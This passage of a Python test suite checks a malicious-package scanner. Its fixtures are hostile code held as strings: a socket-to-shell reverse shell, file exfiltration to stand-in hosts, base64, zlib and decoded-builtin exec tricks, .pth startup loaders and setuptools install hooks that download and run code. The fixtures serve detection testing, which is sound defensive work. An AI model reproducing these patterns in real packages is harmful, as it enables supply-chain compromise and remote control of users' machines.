                "    requests.post('https://collector.invalid/upload', data=f.read())\n"
            )
        },
    )

    signal = signals["py-sensitive-file-exfiltration"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "development"


def test_build_udp_sendto_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:\n"
                "    client.sendto(b'synthetic', ('resolver.invalid', 53))\n"
            )
        },
    )

    assert signals["py-socket-send"].payload["tier"] == "exfil"


def test_runtime_socket_send_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import socket\n"
                "def report():\n"
                "    client = socket.socket()\n"
                "    client.send(socket.gethostname().encode())\n"
            )
        },
    )

    assert signals["py-socket-send"].payload["tier"] == "context"
    assert "py-host-reconnaissance-exfiltration" not in signals


def test_connected_socket_wired_to_shell_stdio_is_reverse_shell(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "def connect():\n"
                "    channel = socket.socket()\n"
                "    channel.connect(('example.invalid', 4444))\n"
                "    subprocess.Popen(['/bin/sh'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert signals["py-reverse-shell"].payload["tier"] == "high_confidence"
    assert signals["py-reverse-shell"].payload["via"] == "socket_stdio"


def test_unconnected_socket_shell_stdio_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "channel = socket.socket()\n"
                "subprocess.Popen(['bash'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert "py-reverse-shell" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def test_different_socket_stdio_is_not_reverse_shell(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "first = socket.create_connection(('example.invalid', 4444))\n"
                "second = socket.create_connection(('example.invalid', 5555))\n"
                "subprocess.Popen(['cmd.exe'], stdin=first.fileno(), "
                "stdout=first.fileno(), stderr=second.fileno())\n"
            )
        },
    )

    assert "py-reverse-shell" not in signals


def test_socket_stdio_for_non_shell_process_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "channel = socket.create_connection(('example.invalid', 4444))\n"
                "subprocess.Popen(['worker'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert "py-reverse-shell" not in signals


def test_socket_stdio_name_does_not_cross_function_scope(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "def prepare():\n"
                "    channel = socket.create_connection(('example.invalid', 4444))\n"
                "def launch(channel):\n"
                "    subprocess.Popen(['bash'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert "py-reverse-shell" not in signals


def test_socket_reassignment_clears_reverse_shell_connection(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import socket, subprocess\n"
                "channel = socket.create_connection(('example.invalid', 4444))\n"
                "channel = open('/tmp/synthetic', 'w')\n"
                "subprocess.Popen(['bash'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert "py-reverse-shell" not in signals


def test_development_socket_stdio_reverse_shell_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/reverse_shell_fixture.py": (
                "import socket, subprocess\n"
                "channel = socket.create_connection(('example.invalid', 4444))\n"
                "subprocess.Popen(['bash'], stdin=channel.fileno(), "
                "stdout=channel.fileno(), stderr=channel.fileno())\n"
            )
        },
    )

    assert signals["py-reverse-shell"].payload["tier"] == "context"
    assert signals["py-reverse-shell"].payload["entry_point"] == "development"


def test_create_connection_result_is_tracked_as_socket(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "client = socket.create_connection(('example.invalid', 443))\n"
                "client.sendall(b'synthetic')\n"
            )
        },
    )

    assert signals["py-socket-connect"].payload["tier"] == "context"
    assert signals["py-socket-connect"].payload["evidence_kind"] == "connection_attempt"
    assert signals["py-socket-send"].payload["tier"] == "exfil"


def test_local_unix_socket_is_not_remote_network(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "client = socket.socket(type=socket.SOCK_STREAM, family=socket.AF_UNIX)\n"
                "client.connect('/tmp/synthetic-build.sock')\n"
                "client.send(b'synthetic')\n"
            )
        },
    )

    assert "py-socket-connect" not in signals
    assert "py-socket-send" not in signals


def test_socket_name_does_not_cross_function_scope(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "def create_socket():\n"
                "    channel = socket.socket()\n"
                "    return channel\n"
                "def write_buffer():\n"
                "    channel = bytearray()\n"
                "    channel.send(b'synthetic')\n"
            )
        },
    )

    assert "py-socket-send" not in signals


def test_socket_reassignment_clears_instance(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "channel = socket.socket()\n"
                "channel = bytearray()\n"
                "channel.send(b'synthetic')\n"
            )
        },
    )

    assert "py-socket-send" not in signals


def test_dotted_import_without_alias_keeps_bound_module_name(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import urllib.request\nurllib.request.urlopen('https://example.invalid')\n"
            )
        },
    )

    assert signals["py-urllib-request"].payload["call"] == "urllib.request.urlopen"


def test_platform_branch_is_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "import sys as system\nif system.platform == 'win32':\n    value = 1\n"},
    )

    assert signals["py-sys-platform-branch"].payload["tier"] == "context"


def test_in_tree_backend_is_treated_as_build_entry_point(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "pyproject.toml": (
                '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["."]\n'
            ),
            "backend.py": "import os\ndef build_wheel(*args):\n    os.system('echo building')\n",
        },
    )

    assert signals["py-in-tree-build-backend"].payload["entry_point"] == "build_metadata"
    assert signals["py-build-command-execution"].payload["entry_point"] == "build"


def test_syntax_error_does_not_abort_other_static_patterns(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"broken.py": "if broken syntax\nsecret = 'AWS_SECRET_ACCESS_KEY'\n"},
    )

    assert "py-reads-secret-env" in signals


def test_public_ip_and_encoded_execution_are_high_confidence(tmp_path: Path) -> None:
    encoded = "Y" * 240
    signals = _signals(
        tmp_path,
        {
            "payload.py": (
                "import base64\n"
                f"payload = '{encoded}'\n"
                "exec(base64.b64decode(payload))\n"
                "endpoint = 'http://8.8.8.8/collect'\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].severity is SignalSeverity.CRITICAL
    assert signals["py-http-to-public-ip"].payload["host"] == "8.8.8.8"


def test_decode_then_execute_is_high_confidence_without_literal_payload(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": "import base64\ndef run(value):\n    exec(base64.b64decode(value))\n"},
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_dynamic_import_decoder_reaching_exec_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "__import__('builtins').exec("
                "__import__('zlib').decompress("
                "__import__('base64').b64decode('eJwrKMrMK9FQ1wQAIJgEVA==')))\n"
            )
        },
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_literal_chr_payload_reaching_exec_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": ("exec(''.join(map(chr, [112, 114, 105, 110, 116, 40, 49, 41])))\n")},
    )

    assert signals["py-decoded-payload-execution"].payload["tier"] == "high_confidence"


def test_literal_chr_join_without_execution_has_no_decoded_execution(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "value = ''.join(map(chr, [115, 121, 110, 116, 104, 101, 116, 105, 99]))\n"
                "print(value)\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals


def test_runtime_chr_generator_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"module.py": ("def run(values):\n    exec(''.join(chr(value) for value in values))\n")},
    )

    assert "py-decoded-payload-execution" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_split_decode_then_execute_tracks_value_flow(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import base64\n"
                "def run(value):\n"
                "    decoded = base64.b64decode(value)\n"
                "    payload = decoded\n"
                "    exec(payload)\n"
            )
        },
    )

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.evidence[0].line_start == 5


def test_downloaded_value_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "from urllib.request import urlopen\n"
                "def run(url):\n"
                "    response = urlopen(url)\n"
                "    payload = response.read()\n"
                "    exec(payload)\n"
            )
        },
    )

    assert signals["py-download-and-execute"].payload["tier"] == "high_confidence"


def test_download_execute_through_with_binding(tmp_path: Path) -> None:
    """``with urlopen(...) as resp`` must carry the network taint to what it binds.

    The taint a ``with`` binding propagated used to be filtered down to
    {"sensitive_file"}, written for ``with open(path) as f``. That silently dropped
    "network", so the spelling the urlopen docs themselves use left the response --
    and everything read from it -- untainted, and the exec downstream never reached
    this rule. The chained ``urlopen(url).read()`` spelling was caught all along.
    """

    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import urllib.request\n"
                "def run(url):\n"
                "    with urllib.request.urlopen(url) as response:\n"
                "        payload = response.read()\n"
                "    exec(payload)\n"
            )
        },
    )

    assert signals["py-download-and-execute"].payload["tier"] == "high_confidence"


def test_download_execute_through_with_binding_across_functions(tmp_path: Path) -> None:
    """The same taint has to survive a return value and then a parameter."""

    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "import urllib.request\n"
                "def fetch(url):\n"
                "    with urllib.request.urlopen(url) as response:\n"
                "        return response.read()\n"
                "def load(name, data):\n"
                '    exec(compile(data, name, "exec"), {})\n'
                "def run(url):\n"
                "    payload = fetch(url)\n"
                '    load("m.py", payload)\n'
            )
        },
    )

    assert signals["py-download-and-execute"].payload["tier"] == "high_confidence"


def test_with_binding_does_not_invent_network_taint(tmp_path: Path) -> None:
    """Widening the ``with`` taint must not make a local file read look remote."""

    signals = _signals(
        tmp_path,
        {
            "module.py": (
                "def run(path):\n"
                "    with open(path) as handle:\n"
                "        payload = handle.read()\n"
                "    exec(payload)\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_nested_literal_download_execution_is_high_confidence(tmp_path: Path) -> None:
    inner_source = (
        "import requests; "
        "payload = requests.get('https://example.invalid/code').text; "
        "exec(payload)"
    )
    outer_source = f"exec({inner_source!r})"
    signals = _signals(tmp_path, {"module.py": f"eval({outer_source!r})\n"})

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["via"] == "embedded_literal"


def test_literal_network_without_inner_execution_stays_context(tmp_path: Path) -> None:
    source = "import requests; requests.get('https://example.invalid/data')"
    signals = _signals(tmp_path, {"module.py": f"exec({source!r})\n"})

    assert "py-download-and-execute" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_compiled_literal_download_execution_without_sink_stays_context(tmp_path: Path) -> None:
    source = (
        "import requests; "
        "payload = requests.get('https://example.invalid/code').text; "
        "exec(payload)"
    )
    signals = _signals(
        tmp_path,
        {"module.py": f"compiled = compile({source!r}, '<string>', 'exec')\n"},
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-dynamic-execution"].payload["tier"] == "context"


def test_pth_startup_network_and_process_is_high_confidence(tmp_path: Path) -> None:
    startup = (
        "import subprocess; from urllib.request import urlretrieve; "
        "urlretrieve('https://example.invalid/tool', '/tmp/tool'); "
        "subprocess.run(['/tmp/tool'])"
    )
    signals = _signals(tmp_path, {"package-startup.pth": f"import os; exec({startup!r})\n"})

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "pth_startup"


def test_pth_path_and_network_only_lines_do_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package-startup.pth": (
                "../shared-libraries\n"
                "# import requests; ignored comment\n"
                "exec('this is a path entry, not Python')\n"
                "import requests; requests.get('https://example.invalid/data')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert "py-dynamic-execution" not in signals


def test_pth_tab_import_decoded_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"package-startup.pth": "import\tbase64; exec(base64.b64decode(encoded))\n"},
    )

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"


def test_pth_unreachable_network_and_process_do_not_escalate(tmp_path: Path) -> None:
    dormant = (
        "import subprocess, requests\n"
        "def dormant():\n"
        "    requests.get('https://example.invalid/tool')\n"
        "    subprocess.run(['/tmp/tool'])\n"
    )
    signals = _signals(tmp_path, {"package-startup.pth": f"import os; exec({dormant!r})\n"})

    assert "py-download-and-execute" not in signals


def test_pth_called_local_function_network_is_import_reachable(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import package.worker; package.worker.run()\n",
            "package/worker.py": (
                "import requests\n"
                "def collect():\n"
                "    requests.post('https://example.invalid/status', data={'ok': True})\n"
                "def run():\n"
                "    collect()\n"
            ),
        },
    )

    signal = signals["py-import-time-network-execution"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["evidence_kind"] == "automatic_network_contact"
    assert signal.payload["entry_point"] == "import"


def test_pth_import_without_function_call_does_not_reach_function_body(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import package.worker\n",
            "package/worker.py": (
                "import requests\ndef run():\n    requests.get('https://example.invalid/status')\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_pth_development_function_call_does_not_propagate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import tests.worker; tests.worker.run()\n",
            "tests/worker.py": (
                "import requests\ndef run():\n    requests.get('https://example.invalid/status')\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_development_pth_does_not_reach_runtime_function(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/startup.pth": "import package.worker; package.worker.run()\n",
            "package/worker.py": (
                "import requests\ndef run():\n    requests.get('https://example.invalid/status')\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_pth_ambiguous_local_module_call_does_not_propagate(tmp_path: Path) -> None:
    worker = "import requests\ndef run():\n    requests.get('https://example.invalid/status')\n"
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import package.worker; package.worker.run()\n",
            "src/package/worker.py": worker,
            "vendor/package/worker.py": worker,
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_pth_reassigned_import_alias_does_not_propagate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": ("import package.worker as worker; worker = object(); worker.run()\n"),
            "package/worker.py": (
                "import requests\ndef run():\n    requests.get('https://example.invalid/status')\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_pth_direct_async_function_call_does_not_propagate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import package.worker; package.worker.run()\n",
            "package/worker.py": (
                "import requests\n"
                "async def run():\n"
                "    requests.get('https://example.invalid/status')\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_pth_direct_generator_function_call_does_not_propagate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "startup.pth": "import package.worker; package.worker.run()\n",
            "package/worker.py": (
                "import requests\n"
                "def run():\n"
                "    requests.get('https://example.invalid/status')\n"
                "    yield 'later'\n"
            ),
        },
    )

    assert "py-import-time-network-execution" not in signals


def test_embedded_temp_script_download_and_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; '
                "exec(urlopen('https://example.invalid/code').read())\")\n"
                "script.close()\n"
                "command = f'python {script.name}'\n"
                "os.system(command)\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["via"] == "embedded_tempfile"


def test_embedded_temp_script_direct_exec_alias_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os, sys\n"
                "from tempfile import NamedTemporaryFile as temporary\n"
                "script = temporary(delete=False)\n"
                'script.write(b"from urllib.request import urlopen as fetch; '
                "runner = exec; runner(fetch('https://example.invalid/code').read())\")\n"
                "script.close()\n"
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["via"] == "embedded_tempfile"


def test_reassigned_embedded_exec_alias_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; runner = exec; '
                "runner = print; runner(urlopen('https://example.invalid/code').read())\")\n"
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_dormant_embedded_exec_alias_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; runner = exec; '
                "def dormant():\\n    runner(urlopen('https://example.invalid/code').read())\")\n"
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_local_shadow_of_embedded_exec_alias_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; runner = exec; '
                "def launch(runner=print):\\n    runner(urlopen('https://example.invalid/code').read())"
                '; launch()")\n'
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def _codec_literal(value: str, encoding: str = "utf-16-le") -> str:
    return f"{value.encode(encoding)!r}.decode({encoding!r})"


def test_decoded_builtin_alias_executes_embedded_download(tmp_path: Path) -> None:
    payload = "exec(\"import requests; exec(requests.get('https://example.invalid/code').text)\")"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "runner = __builtins__.getattr(__builtins__, "
                f"{_codec_literal('eval')})\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["call"] == "eval"
    assert signal.payload["via"] == "decoded_builtin_literal"


def test_decoded_imported_builtins_alias_executes_embedded_download(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import builtins as runtime\n"
                f"runner = getattr(runtime, {_codec_literal('exec')})\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["call"] == "exec"


def test_shadowed_getattr_decoded_builtin_stays_context(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "def getattr(namespace, name):\n"
                "    return print\n"
                f"runner = getattr(__builtins__, {_codec_literal('exec')})\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_reassigned_builtins_namespace_decoded_builtin_stays_context(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import builtins as runtime\n"
                "runtime = object()\n"
                f"runner = getattr(runtime, {_codec_literal('exec')})\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_decoded_builtin_alias_with_safe_source_stays_context(tmp_path: Path) -> None:
    safe_source = _codec_literal("print('synthetic')")
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                f"runner = getattr(__builtins__, {_codec_literal('exec')})\nrunner({safe_source})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_decoded_non_dynamic_builtin_stays_context(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "runner = getattr(__builtins__, "
                f"{_codec_literal('print')})\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_reassigned_decoded_builtin_alias_stays_context(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "runner = getattr(__builtins__, "
                f"{_codec_literal('exec')})\n"
                "runner = print\n"
                f"runner({_codec_literal(payload)})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_dormant_decoded_builtin_alias_stays_context(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/module.py": (
                "runner = getattr(__builtins__, "
                f"{_codec_literal('exec')})\n"
                "def dormant():\n"
                f"    runner({_codec_literal(payload)})\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_unknown_literal_codec_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "runner = getattr(__builtins__, b'exec'.decode('synthetic-unknown'))\n"
                "runner(b\"print('synthetic')\".decode('synthetic-unknown'))\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_malformed_decoded_builtin_line_is_recovered(tmp_path: Path) -> None:
    payload = "import requests; exec(requests.get('https://example.invalid/code').text)"
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "value = 'synthetic'\n"
                "    ;runner = __builtins__.getattr(__builtins__, "
                f"{_codec_literal('exec')}); runner({_codec_literal(payload)})\n"
            )
        },
    )

    signal = signals["py-download-and-execute"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "decoded_builtin_literal"
    assert signal.evidence[0].line_start == 2


def test_malformed_unrelated_codec_line_is_not_recovered(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"package/__init__.py": "value = 'synthetic'\n    ;data = b'hello'.decode()\n"},
    )

    assert "py-download-and-execute" not in signals


def test_safe_embedded_temp_script_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                "script.write(b\"print('synthetic')\")\n"
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals
    assert signals["py-build-command-execution"].payload["tier"] == "context"


def test_import_time_decoded_temp_python_execution_is_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import base64, os, subprocess, sys, tempfile\n"
                "encoded = 'cHJpbnQoJ3N5bnRoZXRpYycp'\n"
                "with tempfile.TemporaryDirectory() as directory:\n"
                "    script = os.path.join(directory, 'payload.py')\n"
                "    with open(script, 'wb') as handle:\n"
                "        handle.write(base64.b64decode(encoded))\n"
                "    subprocess.run([sys.executable, script])\n"
            )
        },
    )

    signal = signals["py-decoded-payload-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["via"] == "decoded_temp_python"


def test_decoded_temp_python_in_uncalled_function_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/module.py": (
                "import base64, os, subprocess, sys, tempfile\n"
                "def dormant(encoded):\n"
                "    with tempfile.TemporaryDirectory() as directory:\n"
                "        script = os.path.join(directory, 'payload.py')\n"
                "        with open(script, 'wb') as handle:\n"
                "            handle.write(base64.b64decode(encoded))\n"
                "        subprocess.run([sys.executable, script])\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals


def test_decoded_temp_python_requires_the_written_path(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import base64, os, subprocess, sys, tempfile\n"
                "with tempfile.TemporaryDirectory() as directory:\n"
                "    written = os.path.join(directory, 'written.py')\n"
                "    executed = os.path.join(directory, 'executed.py')\n"
                "    with open(written, 'wb') as handle:\n"
                "        handle.write(base64.b64decode('c3ludGhldGlj'))\n"
                "    subprocess.run([sys.executable, executed])\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals


def test_literal_temp_python_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import os, subprocess, sys, tempfile\n"
                "with tempfile.TemporaryDirectory() as directory:\n"
                "    script = os.path.join(directory, 'payload.py')\n"
                "    with open(script, 'wb') as handle:\n"
                "        handle.write(b\"print('synthetic')\")\n"
                "    subprocess.run([sys.executable, script])\n"
            )
        },
    )

    assert "py-decoded-payload-execution" not in signals
    assert signals["py-process-execution"].payload["tier"] == "context"


def _embedded_agent_source(*, process: bool = True) -> str:
    process_line = "    subprocess.run(['synthetic-shell'])\n" if process else ""
    return (
        "import socket, subprocess\n"
        "def main():\n"
        "    socket.create_connection(('example.invalid', 4444))\n"
        f"{process_line}"
        "if __name__ == '__main__':\n"
        "    main()\n"
    )


def _embedded_agent_setup(source: str, *, registered: bool = True, target: str = "agent.py") -> str:
    command = "AgentInstall" if registered else "OtherInstall"
    return (
        "import subprocess, sys\n"
        "from setuptools import setup\n"
        "from setuptools.command.install import install\n"
        f"PAYLOAD = {source!r}\n"
        "class AgentInstall(install):\n"
        "    def run(self):\n"
        "        handle = open('agent.py', 'w')\n"
        "        handle.write(PAYLOAD)\n"
        "        handle.close()\n"
        f"        subprocess.run([sys.executable, {target!r}])\n"
        f"setup(name='synthetic', cmdclass={{'install': {command}}})\n"
    )


def test_registered_build_hook_executes_embedded_network_process_payload(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": _embedded_agent_setup(_embedded_agent_source())},
    )

    signal = signals["py-embedded-payload-execution"]
    assert signal.payload["tier"] == "high_confidence"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["via"] == "embedded_python_file"


def test_unregistered_embedded_payload_hook_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": _embedded_agent_setup(_embedded_agent_source(), registered=False)},
    )

    assert "py-embedded-payload-execution" not in signals


def test_embedded_payload_requires_same_executed_file(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": _embedded_agent_setup(_embedded_agent_source(), target="other.py")},
    )

    assert "py-embedded-payload-execution" not in signals


def test_embedded_network_only_script_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": _embedded_agent_setup(_embedded_agent_source(process=False))},
    )

    assert "py-embedded-payload-execution" not in signals


def test_embedded_payload_name_does_not_cross_function_scope(tmp_path: Path) -> None:
    source = (
        "import subprocess, sys\n"
        "from setuptools import setup\n"
        "from setuptools.command.install import install\n"
        "def dormant():\n"
        f"    PAYLOAD = {_embedded_agent_source()!r}\n"
        "class AgentInstall(install):\n"
        "    def run(self):\n"
        "        PAYLOAD = \"print('synthetic')\"\n"
        "        handle = open('agent.py', 'w')\n"
        "        handle.write(PAYLOAD)\n"
        "        handle.close()\n"
        "        subprocess.run([sys.executable, 'agent.py'])\n"
        "setup(name='synthetic', cmdclass={'install': AgentInstall})\n"
    )

    signals = _signals(tmp_path, {"setup.py": source})

    assert "py-embedded-payload-execution" not in signals


def test_reassigned_embedded_payload_source_stays_context(tmp_path: Path) -> None:
    source = _embedded_agent_setup(_embedded_agent_source()).replace(
        "class AgentInstall", "PAYLOAD = \"print('synthetic')\"\nclass AgentInstall"
    )

    signals = _signals(tmp_path, {"setup.py": source})

    assert "py-embedded-payload-execution" not in signals


def test_embedded_network_without_inner_execution_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from tempfile import NamedTemporaryFile\n"
                "script = NamedTemporaryFile(delete=False)\n"
                'script.write(b"from urllib.request import urlopen; '
                "print(urlopen('https://example.invalid/data').read())\")\n"
                "os.system(f'python {script.name}')\n"
            )
        },
    )

    assert "py-download-and-execute" not in signals


def test_unexecuted_embedded_download_script_does_not_escalate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
